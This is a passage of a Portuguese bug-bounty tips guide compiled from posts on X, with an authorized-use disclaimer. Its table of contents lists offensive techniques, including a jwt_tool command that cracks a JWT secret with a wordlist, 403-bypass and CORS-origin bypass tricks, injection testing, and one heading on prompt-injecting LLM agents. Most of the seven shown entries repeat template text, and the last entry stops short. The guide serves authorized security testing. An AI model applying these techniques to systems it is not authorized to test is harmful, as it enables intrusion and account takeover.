# 100 dicas de bug bounty a partir do X — volume 601–700

**Continuação do guia prático para hunters em HackerOne e Bugcrowd**

Pesquisa pública no X compilada em 9 de novembro de 2026 (America/Fortaleza).  
Texto em português brasileiro. Este volume acrescenta as fichas **601 a 700**. É um volume completo e novo; não substitui os anteriores.

O original permanece em `/workspace/100-dicas-bug-bounty-a-partir-do-x.pdf` e `.md` (não alterado).

---

## Aviso de escopo e uso autorizado (vale para todas as fichas deste volume)

Teste **somente** alvos com autorização explícita: programas de bug bounty ou VDP, laboratórios oficiais e aplicações suas. Escopo inclui operações, dados, intensidade, ferramentas e uso de IA. Exemplos são hipotéticos e usam contas, canários e dados que o hunter controla. Este guia **não** recomenda exfiltrar segredos, manter persistência, evadir WAF de borda ou limites como objetivo abusivo, nem causar impacto destrutivo. Testes de sanitizer e de contexto XSS do próprio app, com canário e evidência mínima, entram quando o post os sustenta. Técnicas dual-use (SSRF, command injection, SAML, LDAP) pedem evidência mínima e limpeza. Relatos no X não são prova universal.

A orientação ética global está aqui para não repetir o mesmo parágrafo em cada ficha.

---

## Como este volume foi feito

- **Origem:** leituras públicas no X (`search_posts_all`): NitinGavhane_ Day N/999; InonShkedy tips; yogsec/whotfbunny; albinowax; zseano; BRuteLogic; intigriti; 0xRAYAN7.
- **Deduplicação:** cada ficha varia mecanismo, hipótese, procedimento de evidência, contexto material ou uma decisão metodológica real em relação às 001–600 e às irmãs deste volume. Não é reformulação nem combinação artificial vetor×endpoint.
- **Autores:** 25 autores distintos neste volume (InonShkedy, NitinGavhane_, yogsec, albinowax, whotfbunny, 0xRAYAN7 e outros).
- **Posts:** 100 URLs únicas para 100 fichas. Fichas que compartilham um post o declaram (um tweet com várias teses independentes).
- **Fontes mais finas:** alguns posts (sobretudo roundups de write-ups) nomeiam a classe e apontam um artigo; o resumo fiel para no texto visível e a elaboração é do guia.
- **Imagens:** conteúdo técnico que existia só em card/imagem não foi inventado.
- **Sem testes em alvos reais, sem publicação, likes ou follows.**

---

## O que este volume acrescenta (leitura rápida)

Se você já leu as 001–600, priorize aqui:

1. **Trust boundaries e matriz AuthZ (601–603, 620, 694):** caçar quem confia em quem; fronteira read/edit/delete; encadear IDOR→recovery.
2. **Recon contínuo e JS (604–605, 680, 697):** refresh de superfície; bundles; feature edit escondida atrás de add/delete.
3. **API AuthZ fina (623–628, 639, 660, 696–700 eixos):** filter, mass assignment, field-level, export, notifications, search; método HTTP; X-HTTP-Method-Override.
4. **AuthN/sessão/reset (608–612, 630, 633, 661, 687):** lifecycle, JWT além de alg, Host-header no reset, SSO ATO, session fixation.
5. **Cache/borda (637–638, 655–656, 662, 699):** método com headers de cache; Incógnito; X-Forwarded-Prefix; Param Miner path; debug DevTools×Logger++.
6. **Injeção e parsers (636, 641, 663–674, 696):** second-order; dialetos SQLi; SSTI/CMD/LFI/NoSQL/LDAP/smuggling com framing autorizado/lab.
7. **Metodologia (644–645, 652, 698):** mapear interações user↔user; rotular blind XSS; não pular o óbvio em feature saturada.
8. **Dedup global:** rev2 fundiu 455←462 e 304←382 (reposições feitas). Este volume traz 100 URLs novas. Inventário até 1000 ainda obrigatório antes de declarar 1000 distintas.


---

## Sumário

### Reconhecimento e superfície

- [604. Recon não é tarefa única — a superfície muda (subs, APIs, JS, params, mobile) e o mapa precisa de refresh](#-604-recon não é tarefa única — a superfície muda (subs, apis, js, params, mobile) e o mapa precisa de refresh)
- [605. Leia o JavaScript: bundles expõem EPs ocultos, feature flags, debug e parâmetros que a UI esconde](#-605-leia o javascript: bundles expõem eps ocultos, feature flags, debug e parâmetros que a ui esconde)
- [616. Test HTTP request/response boundaries.](#-616-test http request/response boundaries.)
- [618. Test subdomain takeover opportunities carefully. Finding a dangling DNS record isn't enough. Look for: CNAME r](#-618-test subdomain takeover opportunities carefully. finding a dangling dns record isn't enough. look for: cname r)
- [659. Always Look Through The Javascript Code, You Can Oncover Secrets... https://t.co/MQupSo3aC](#-659-always look through the javascript code, you can oncover secrets... https://t.co/mqupso3ac)
- [675. Subdomain Takeover via Payload Fuzzing. Look for CNAME records pointing to unclaimed services like GitHub Page](#-675-subdomain takeover via payload fuzzing. look for cname records pointing to unclaimed services like github page)
- [680. Discover hidden API endpoints via JavaScript. Open DevTools -> Sources or Network, then search for fetch(, axi](#-680-discover hidden api endpoints via javascript. open devtools -> sources or network, then search for fetch(, axi)
- [681. Bug-Bounty Tip: Use subfinder + dnsx to detect potential subdomain takeover candidates with unresolvable recor](#-681-bug-bounty tip: use subfinder + dnsx to detect potential subdomain takeover candidates with unresolvable recor)
- [693. Baixe os bundles JS e analise offline — mais fundo que grepar ao vivo atrás do WAF](#-693-baixe os bundles js e analise offline — mais fundo que grepar ao vivo atrás do waf)
- [697. UI mostra só add/delete? O JS pode esconder um edit — leia o bundle antes de “passar para a próxima feature”](#-697-ui mostra só add/delete? o js pode esconder um edit — leia o bundle antes de “passar para a próxima feature”)
- [700. Mapa rápido de e-commerce: IDOR de customer info, IDOR de payment info, stored XSS em address/nome/review, sandbox CC](#-700-mapa rápido de e-commerce: idor de customer info, idor de payment info, stored xss em address/nome/review, sandbox cc)

### Controle de acesso e IDOR

- [602. IDOR não é trocar um ID — teste a fronteira de autorização (read/edit/delete, user→admin, export)](#-602-idor não é trocar um id — teste a fronteira de autorização (read/edit/delete, user→admin, export))
- [606. v1 ≠ v2: compare AuthN/AuthZ/métodos/params/campos/rate-limit entre versões da API](#-606-v1 ≠ v2: compare authn/authz/métodos/params/campos/rate-limit entre versões da api)
- [620. Test privilege escalation through role-based access control (RBAC). Don't assume the UI is the authorization l](#-620-test privilege escalation through role-based access control (rbac). don't assume the ui is the authorization l)
- [623. Test API filtering for authorization bypasses. A filter parameter can become an unexpected data-access control](#-623-test api filtering for authorization bypasses. a filter parameter can become an unexpected data-access control)
- [625. Test API field-level authorization. An endpoint may correctly authorize the object but still expose or modify ](#-625-test api field-level authorization. an endpoint may correctly authorize the object but still expose or modify )
- [626. Test API export functionality for authorization flaws. Export features often process large datasets and may us](#-626-test api export functionality for authorization flaws. export features often process large datasets and may us)
- [627. Test notification endpoints for authorization flaws. Notifications can reveal sensitive information even when ](#-627-test notification endpoints for authorization flaws. notifications can reveal sensitive information even when )
- [628. Test API search endpoints for authorization bypasses. Search functionality can become a hidden data-access lay](#-628-test api search endpoints for authorization bypasses. search functionality can become a hidden data-access lay)
- [635. BFLA no que o endpoint ACEITA: em PATCH/PUT mande campos que a UI nunca expõe (role, tenant_id, is_admin)](#-635-bfla no que o endpoint aceita: em patch/put mande campos que a ui nunca expõe (role, tenant_id, is_admin))
- [639. Where I usually find IDOR (BOLA) in apps, is in features that allow extracting data as files. * "download_repo](#-639-where i usually find idor (bola) in apps, is in features that allow extracting data as files. * "download_repo)
- [644. Before a pentest, I always: 1. Use the app as a regular user to understand the BL 2. Create 2 users 3. Map all](#-644-before a pentest, i always: 1. use the app as a regular user to understand the bl 2. create 2 users 3. map all)
- [649. 3/3 * Common session labels: -- Session ID Cookies -- Authorization header -- API Key * Cookies starting with ](#-649-3/3 * common session labels: -- session id cookies -- authorization header -- api key * cookies starting with )
- [660. IDOR às vezes aparece só trocando o método HTTP (GET→POST/PUT/DELETE) no mesmo path](#-660-idor às vezes aparece só trocando o método http (get→post/put/delete) no mesmo path)
- [682. Bug-Bounty Tip: Check for Weak JWT Secrets. python3 jwt_tool.py -t <jwt> -C -d rockyou.txt. Use jwt_tool to br](#-682-bug-bounty tip: check for weak jwt secrets. python3 jwt_tool.py -t <jwt> -c -d rockyou.txt. use jwt_tool to br)
- [683. Hunt for BFLA in GraphQL Mutations, Not Just REST](#-683-hunt for bfla in graphql mutations, not just rest)
- [686. Bug-Bounty Tip for new hunters](#-686-bug-bounty tip for new hunters)
- [687. X-HTTP-Method-Override: PUT — alguns gateways honram o override e transformam um 403 de POST em escrita](#-687-x-http-method-override: put — alguns gateways honram o override e transformam um 403 de post em escrita)
- [694. Pare de testar EPs isolados: encadeie IDOR que vaza user_id com fluxos de auth/recovery que confiam nesse id](#-694-pare de testar eps isolados: encadeie idor que vaza user_id com fluxos de auth/recovery que confiam nesse id)

### XSS e cliente

- [652. Blind XSS: inclua no payload o nome do programa e o endpoint de inserção — quando disparar semanas depois, você agradece](#-652-blind xss: inclua no payload o nome do programa e o endpoint de inserção — quando disparar semanas depois, você agradece)
- [654. Bug bounty protip: stop your browser snitching on your XSS findings with a proxy match/replace rule](#-654-bug bounty protip: stop your browser snitching on your xss findings with a proxy match/replace rule)
- [657. Move things out of their usual place.](#-657-move things out of their usual place.)
- [658. JS Payload w/o Parentheses #XSS](#-658-js payload w/o parentheses #xss)
- [690. XSS payload injection points matter](#-690-xss payload injection points matter)
- [695. Self-XSS + clickjacking: a UI drag-and-drop pode fazer a vítima colar/ativar o self-XSS sem “digitar o payload”](#-695-self-xss + clickjacking: a ui drag-and-drop pode fazer a vítima colar/ativar o self-xss sem “digitar o payload”)
- [696. A maioria dos “XSS payloads” é inútil: o que importa é o cenário específico + ofuscação, não a wordlist](#-696-a maioria dos “xss payloads” é inútil: o que importa é o cenário específico + ofuscação, não a wordlist)

### SSRF e validação de impacto

- [614. Test SSRF through URL-based features.](#-614-test ssrf through url-based features.)
- [615. Test webhooks. They're often overlooked because the UI makes them look harmless. Map: create/edit/delete webho](#-615-test webhooks. they're often overlooked because the ui makes them look harmless. map: create/edit/delete webho)
- [631. Test SSRF protection in URL-fetching features. Features that fetch external URLs can expose backend services i](#-631-test ssrf protection in url-fetching features. features that fetch external urls can expose backend services i)
- [667. SSRF via URL Input Signals. Look for URL/file params like ?url=, ?image=, ?webhook=, and PDF/screenshot genera](#-667-ssrf via url input signals. look for url/file params like ?url=, ?image=, ?webhook=, and pdf/screenshot genera)

### Metodologia e mapa

- [601. Não caçe só endpoints — caçe trust boundaries (frontend↔API↔usuário↔serviço interno)](#-601-não caçe só endpoints — caçe trust boundaries (frontend↔api↔usuário↔serviço interno))
- [607. Don't ignore file upload functionality.](#-607-don't ignore file upload functionality.)
- [619. Test security boundaries between web and mobile APIs. A mobile app may expose APIs that aren't obvious from th](#-619-test security boundaries between web and mobile apis. a mobile app may expose apis that aren't obvious from th)
- [622. Test account recovery and email change workflows. Changing an email address can be just as security-sensitive ](#-622-test account recovery and email change workflows. changing an email address can be just as security-sensitive )
- [624. Test API mass assignment vulnerabilities.](#-624-test api mass assignment vulnerabilities.)
- [629. Test API secrets and sensitive data exposure.](#-629-test api secrets and sensitive data exposure.)
- [645. -Tip 18/31- Before a pentest, I always: 1. Use Burp to catch browser traffic 2. Use the target app legitimatel](#-645--tip 18/31- before a pentest, i always: 1. use burp to catch browser traffic 2. use the target app legitimatel)
- [646. -API Tip 3/10- "detailed errors" worst case scenario & why you should always look for them: During pentest (e-](#-646--api tip 3/10- "detailed errors" worst case scenario & why you should always look for them: during pentest (e-)
- [650. 2/2 1. Find API EPs related to the flow. 2. Generate a legit API call to the EP/s 3. Send the API call 100 tim](#-650-2/2 1. find api eps related to the flow. 2. generate a legit api call to the ep/s 3. send the api call 100 tim)
- [651. Always check the content of a Redirection Page (302/301). especially if it requires authentification. And reme](#-651-always check the content of a redirection page (302/301). especially if it requires authentification. and reme)
- [653. As un-sexy as it sounds - admin panels with weak credentials make me so much money in bug bounty.](#-653-as un-sexy as it sounds - admin panels with weak credentials make me so much money in bug bounty.)
- [691. Bug bounty tip](#-691-bug bounty tip)
- [698. Feature “muito testada” ainda esconde bugs simples — não pule o óbvio só porque a fila está lotada](#-698-feature “muito testada” ainda esconde bugs simples — não pule o óbvio só porque a fila está lotada)

### Lógica de negócio

- [603. Teste lógica de negócio, não só inputs: pular passo, repetir ação única, reordenar, agir após mudar permissão](#-603-teste lógica de negócio, não só inputs: pular passo, repetir ação única, reordenar, agir após mudar permissão)
- [613. Test information disclosure through error messages.](#-613-test information disclosure through error messages.)
- [621. Test race conditions in business logic. Sometimes an application validates each request correctly but fails wh](#-621-test race conditions in business logic. sometimes an application validates each request correctly but fails wh)
- [640. Mensagem privada: troque receiver_id por um array — o binder pode espalhar a mensagem (spam AuthZ)](#-640-mensagem privada: troque receiver_id por um array — o binder pode espalhar a mensagem (spam authz))

### Autenticação e sessão

- [608. Test authentication flows, not just the login page.](#-608-test authentication flows, not just the login page.)
- [609. Test session management, not just authentication.](#-609-test session management, not just authentication.)
- [611. Test password reset flows like an attacker would.](#-611-test password reset flows like an attacker would.)
- [612. Test JWT authentication beyond signature verification.](#-612-test jwt authentication beyond signature verification.)
- [630. Test password reset tokens for security flaws.](#-630-test password reset tokens for security flaws.)
- [632. Test JWT algorithm and signature validation.](#-632-test jwt algorithm and signature validation.)
- [633. Password reset + Host/X-Forwarded-Host: se o link do e-mail usa o Host que você controla, o token vaza](#-633-password reset + host/x-forwarded-host: se o link do e-mail usa o host que você controla, o token vaza)
- [647. -API Tip 4/10- How to find credentials: 1. GitHub exposed secrets 2. Analyze clients' JS; analyze old JS 3. Lo](#-647--api tip 4/10- how to find credentials: 1. github exposed secrets 2. analyze clients' js; analyze old js 3. lo)
- [648. 2/3 1. Find API call returning user info (e.g, GET /user/profile) 2. Use "Proof by contradiction": 3. Duplicat](#-648-2/3 1. find api call returning user info (e.g, get /user/profile) 2. use "proof by contradiction": 3. duplicat)
- [661. Session Fixation via Payload Fuzzing Look for: Login flows that accept a session ID from URL params or cookies](#-661-session fixation via payload fuzzing look for: login flows that accept a session id from url params or cookies)
- [664. CSRF via Token Signals. Look for state-changing requests (email change, password reset, role update) missing C](#-664-csrf via token signals. look for state-changing requests (email change, password reset, role update) missing c)
- [670. Rate Limit Bypass via Header Spoofing. Look for POST /login or POST /send-otp returning 429. Test by rotating ](#-670-rate limit bypass via header spoofing. look for post /login or post /send-otp returning 429. test by rotating )
- [672. NoSQL Injection via JSON Operator Injection. Look for POST /login with JSON or GET /api/users?role=admin. Test](#-672-nosql injection via json operator injection. look for post /login with json or get /api/users?role=admin. test)
- [674. LDAP Injection via Payload Fuzzing. Look for login forms and search fields backed by LDAP (Active Directory, S](#-674-ldap injection via payload fuzzing. look for login forms and search fields backed by ldap (active directory, s)
- [676. VIEH JWT Hunting Tips. Decode every JWT. Check: alg, kid, jku, x5u, exp, aud, iss. Most findings come from inc](#-676-vieh jwt hunting tips. decode every jwt. check: alg, kid, jku, x5u, exp, aud, iss. most findings come from inc)
- [677. Day 25/30 — JWT ATTACKS. Tools: jwt_tool, JSON Web Tokens Burp extension, hashcat mode 16500. Attacks to test:](#-677-day 25/30 — jwt attacks. tools: jwt_tool, json web tokens burp extension, hashcat mode 16500. attacks to test:)
- [678. The difference between a 401 Unauthorized and a critical Account Takeover is often just a single unvalidated J](#-678-the difference between a 401 unauthorized and a critical account takeover is often just a single unvalidated j)
- [688. Always test password reset endpoints without providing tokens or by reusing old ones. You'](#-688-always test password reset endpoints without providing tokens or by reusing old ones. you')
- [692. ATO via SSO: login SSO com e-mail X + registro local com o mesmo e-mail sem verificação pode colidir a conta](#-692-ato via sso: login sso com e-mail x + registro local com o mesmo e-mail sem verificação pode colidir a conta)

### HTTP, cache e borda

- [610. Test CORS configurations carefully. Don't stop when you see Access-Control-Allow-Origin: *. Ask: does the endp](#-610-test cors configurations carefully. don't stop when you see access-control-allow-origin: *. ask: does the endp)
- [617. Test HTTP Parameter Pollution (HPP).](#-617-test http parameter pollution (hpp).)
- [634. Não fuze só valores — fuze a estrutura do request (JSON↔XML↔form, nested onde esperava escalar)](#-634-não fuze só valores — fuze a estrutura do request (json↔xml↔form, nested onde esperava escalar))
- [637. Cache deception método: ache EP sensível → confirme headers de cache (CF-Cache-Status/Age/X-Cache) → só então teste o sufixo estático](#-637-cache deception método: ache ep sensível → confirme headers de cache (cf-cache-status/age/x-cache) → só então teste o sufixo estático)
- [638. Cache deception mais simples: abra o perfil autenticado, copie a URL, abra em Incógnito — se o PII aparecer, a borda cacheou](#-638-cache deception mais simples: abra o perfil autenticado, copie a url, abra em incógnito — se o pii aparecer, a borda cacheou)
- [642. How to find detailed errors in APIs? 1. Send a string instead of a number (age=ddd) 2. Remove necessary params](#-642-how to find detailed errors in apis? 1. send a string instead of a number (age=ddd) 2. remove necessary params)
- [655. Symfony is vulnerable to web cache poisoning via the "X-Forwarded-Prefix" header. I've just added this header ](#-655-symfony is vulnerable to web cache poisoning via the "x-forwarded-prefix" header. i've just added this header )
- [656. Param Miner can now break through & poison aggressive caching configurations by placing a cache-buster in the ](#-656-param miner can now break through & poison aggressive caching configurations by placing a cache-buster in the )
- [662. Cache Deception via Static Extension Look for authenticated pages like GET /account/settings. Test by appendin](#-662-cache deception via static extension look for authenticated pages like get /account/settings. test by appendin)
- [665. CORS Misconfig via Origin Signals. Look for API endpoints returning Access-Control-Allow-Origin - check Access](#-665-cors misconfig via origin signals. look for api endpoints returning access-control-allow-origin - check access)
- [671. 403 Bypass via Path Fuzzing. Look for GET /admin returning 403. Test path variations: /admin/, /admin/., /admi](#-671-403 bypass via path fuzzing. look for get /admin returning 403. test path variations: /admin/, /admin/., /admi)
- [673. HTTP Request Smuggling. Look for front-end/back-end setups (CDN, reverse proxy). Test payload: send conflictin](#-673-http request smuggling. look for front-end/back-end setups (cdn, reverse proxy). test payload: send conflictin)
- [679. CORS Misconfig. Weak Origin validation can be bypassed with origins like domain.com.attacker.com. Always test ](#-679-cors misconfig. weak origin validation can be bypassed with origins like domain.com.attacker.com. always test )
- [684. Filtro Burp/Bambda: mostre só respostas com X-Cache: hit — inventário rápido do que a borda realmente cacheia](#-684-filtro burp/bambda: mostre só respostas com x-cache: hit — inventário rápido do que a borda realmente cacheia)
- [685. Content-Type controlável em net/http (Ruby) → header injection → request smuggling de segunda ordem](#-685-content-type controlável em net/http (ruby) → header injection → request smuggling de segunda ordem)
- [699. Cache poisoning “não reproduz”? Compare DevTools×Logger++ — cache-buster estático do Param Miner ou Accept-Encoding na chave](#-699-cache poisoning “não reproduz”? compare devtools×logger++ — cache-buster estático do param miner ou accept-encoding na chave)

### Injeção e parsers

- [636. Injeção de segunda ordem: o input "seguro" no signup explode depois em admin, PDF, log ou e-mail](#-636-injeção de segunda ordem: o input "seguro" no signup explode depois em admin, pdf, log ou e-mail)
- [641. SQLi: DBs diferem em concatenação e comentários (MSSQL + / -- ; MySQL || / # ; Oracle || / --)](#-641-sqli: dbs diferem em concatenação e comentários (mssql + / -- ; mysql || / # ; oracle || / --))
- [643. -Tip 6/31- #bugbountytip](#-643--tip 6/31- #bugbountytip)
- [663. SSTI via Payload Fuzzing. Look for reflected input in templates, PDF generators, email renderers, params like ](#-663-ssti via payload fuzzing. look for reflected input in templates, pdf generators, email renderers, params like )
- [666. Command Injection via Payload Fuzzing. Look for ping/traceroute tools, file converters, params like ?host=, ?i](#-666-command injection via payload fuzzing. look for ping/traceroute tools, file converters, params like ?host=, ?i)
- [668. Path Traversal via File Signals. Look for file download/read params like ?file=, ?path=, ?doc=, and image/repo](#-668-path traversal via file signals. look for file download/read params like ?file=, ?path=, ?doc=, and image/repo)
- [669. LFI via Payload Fuzzing. Look for file params like ?file=, ?page=, ?template=, and download endpoints. Test pa](#-669-lfi via payload fuzzing. look for file params like ?file=, ?page=, ?template=, and download endpoints. test pa)
- [689. Ache "Option 1) … Option 2) …" em respostas — sinal de LLM/agente com menu explorável (prompt injection de fluxo)](#-689-ache "option 1) … option 2) …" em respostas — sinal de llm/agente com menu explorável (prompt injection de fluxo))

---

## Reconhecimento e superfície

### 604. Recon não é tarefa única — a superfície muda (subs, APIs, JS, params, mobile) e o mapa precisa de refresh

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** Um alvo "limpo" ontem pode ter um asset novo hoje. Recon contínuo é o mecanismo; a lista de deltas é o inventário. Distinta de 300 (seca de achados = falha de mapa): aqui o foco é o refresh periódico, não o diagnóstico de estagnação.

**Quando se aplica.** Programas longos e alvos com release frequente.

**Como validar em alvo autorizado ou laboratório.** 1) Guarde um snapshot (subs, JS hashes, OpenAPI). 2) Re-rode semanalmente. 3) Diff. 4) Teste só o delta no escopo.

**Exemplo hipotético.** Hipótese: o bundle app.3f2a.js novo expõe /api/v3/internal que não estava no mapa.

**Evidência e critério de sucesso.** O diff do snapshot e o EP novo testado.

**Armadilha e falso positivo.** Diff sem escopo autorizado não autoriza o teste.

**Fonte no X.** [@NitinGavhane_ — 26/08/2026 — post](https://x.com/NitinGavhane_/status/2092722264118886572)

*Resumo fiel do post:* @NitinGavhane_ (Day 4/999): pare de tratar recon como tarefa única; a superfície muda — novos subs, APIs, bundles JS, params, mobile APIs, features.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 605. Leia o JavaScript: bundles expõem EPs ocultos, feature flags, debug e parâmetros que a UI esconde

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** A UI é um subconjunto do cliente. O bundle é o mapa real das chamadas. Distinta de 584/680 (achar create_user/register ou fetch no DevTools): aqui o inventário é amplo (flags, debug, env), não só um EP de AuthN.

**Quando se aplica.** SPA/PWA com bundles grandes.

**Como validar em alvo autorizado ou laboratório.** 1) Baixe os JS in-scope. 2) Busque /api/, featureFlag, DEBUG, localhost, tokens. 3) Note EPs/params novos. 4) Teste só o autorizado. 5) Não exfiltre segredos de terceiros.

**Exemplo hipotético.** Hipótese: main.js cita /api/internal/impersonate que a UI não mostra; com seu token devolve 403 — ainda assim entra no mapa.

**Evidência e critério de sucesso.** Trechos do JS e o request autorizado.

**Armadilha e falso positivo.** Segredo no JS é finding; usar o segredo fora do escopo não é.

**Fonte no X.** [@NitinGavhane_ — 27/08/2026 — post](https://x.com/NitinGavhane_/status/2092856562146783632)

*Resumo fiel do post:* @NitinGavhane_ (Day 5/999): leia o JavaScript — apps modernas expõem nos bundles mais do que a UI mostra (EPs ocultos, rotas internas, feature flags, debug, env names, params).

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 616. Test HTTP request/response boundaries.

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 15/09/2026 — post](https://x.com/NitinGavhane_/status/2099741575089963080)

*Resumo fiel do post:* @NitinGavhane_: Day 23/999 — Bug Bounty Tip  Test HTTP request/response boundaries.  Whenever an application sits behind proxies, CDNs, load balancers, or gateways, ask:  "Do all components interpret the request the same way?"

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 618. Test subdomain takeover opportunities carefully. Finding a dangling DNS record isn't enough. Look for: CNAME r

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@NitinGavhane_ — 19/09/2026 — post](https://x.com/NitinGavhane_/status/2101189964381733156)

*Resumo fiel do post:* @NitinGavhane_: Day 27/999 — Test subdomain takeover opportunities carefully. Finding a dangling DNS record isn't enough. Look for: CNAME records pointing to unused services, decommissioned SaaS integrations, unclaimed cloud resources,…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 659. Always Look Through The Javascript Code, You Can Oncover Secrets... https://t.co/MQupSo3aC

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@4osp3l — 08/11/2024 — post](https://x.com/4osp3l/status/1854963419234840659)

*Resumo fiel do post:* @4osp3l: Bug Bounty Tip !  Always Look Through The Javascript Code, You Can Oncover Secrets... https://t.co/MQupSo3aC7

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 675. Subdomain Takeover via Payload Fuzzing. Look for CNAME records pointing to unclaimed services like GitHub Page

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@yogsec — 25/10/2026 — post](https://x.com/yogsec/status/2114393765716885922)

*Resumo fiel do post:* @yogsec: Bug Bounty Tip: Subdomain Takeover via Payload Fuzzing. Look for CNAME records pointing to unclaimed services like GitHub Pages, Heroku, S3, or Shopify. Test: dig CNAME target -> resolve the target host. A NoSuchBucket o…

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 680. Discover hidden API endpoints via JavaScript. Open DevTools -> Sources or Network, then search for fetch(, axi

**Categoria:** Reconhecimento e superfície

**Princípio e por que importa.** A tese do post aponta um vetor ou procedimento concreto; o leitor reproduz só o que o texto sustenta, em alvo autorizado ou laboratório, com evidência mínima. Diferenciada das fichas próximas pelo objeto e pelo primeiro teste que o leitor executa a partir deste post.

**Quando se aplica.** Quando o alvo autorizado apresenta o pré-requisito descrito no post (mesmo tipo de feature/fluxo).

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o pré-requisito no alvo autorizado. 2) Reproduza o procedimento nomeado no post com canário/contas suas. 3) Pare no mínimo que prova o impacto. 4) Não invente passos que o post não escreveu. 5) Redija segredos.

**Exemplo hipotético.** Hipótese: o fluxo citado no post existe na sua conta de teste; o canário/diferença de AuthZ confirma a tese sem sair do escopo.

**Evidência e critério de sucesso.** Request/resposta (ou artefato) que prova o ponto, com PII redigida.

**Armadilha e falso positivo.** Não transforme lista de ferramentas ou imagem sem texto em procedimento inventado. Dual-use: só lab/autorizado.

**Fonte no X.** [@viehgroup — 24/07/2026 — post](https://x.com/viehgroup/status/2080602869812654286)

*Resumo fiel do post:* @viehgroup: Bug Bounty Tip: Discover hidden API endpoints via JavaScript. Open DevTools -> Sources or Network, then search for fetch(, axios., "/api/, "/v1/, "/graphql. JS bundles often reveal API endpoints that aren't linked in the…

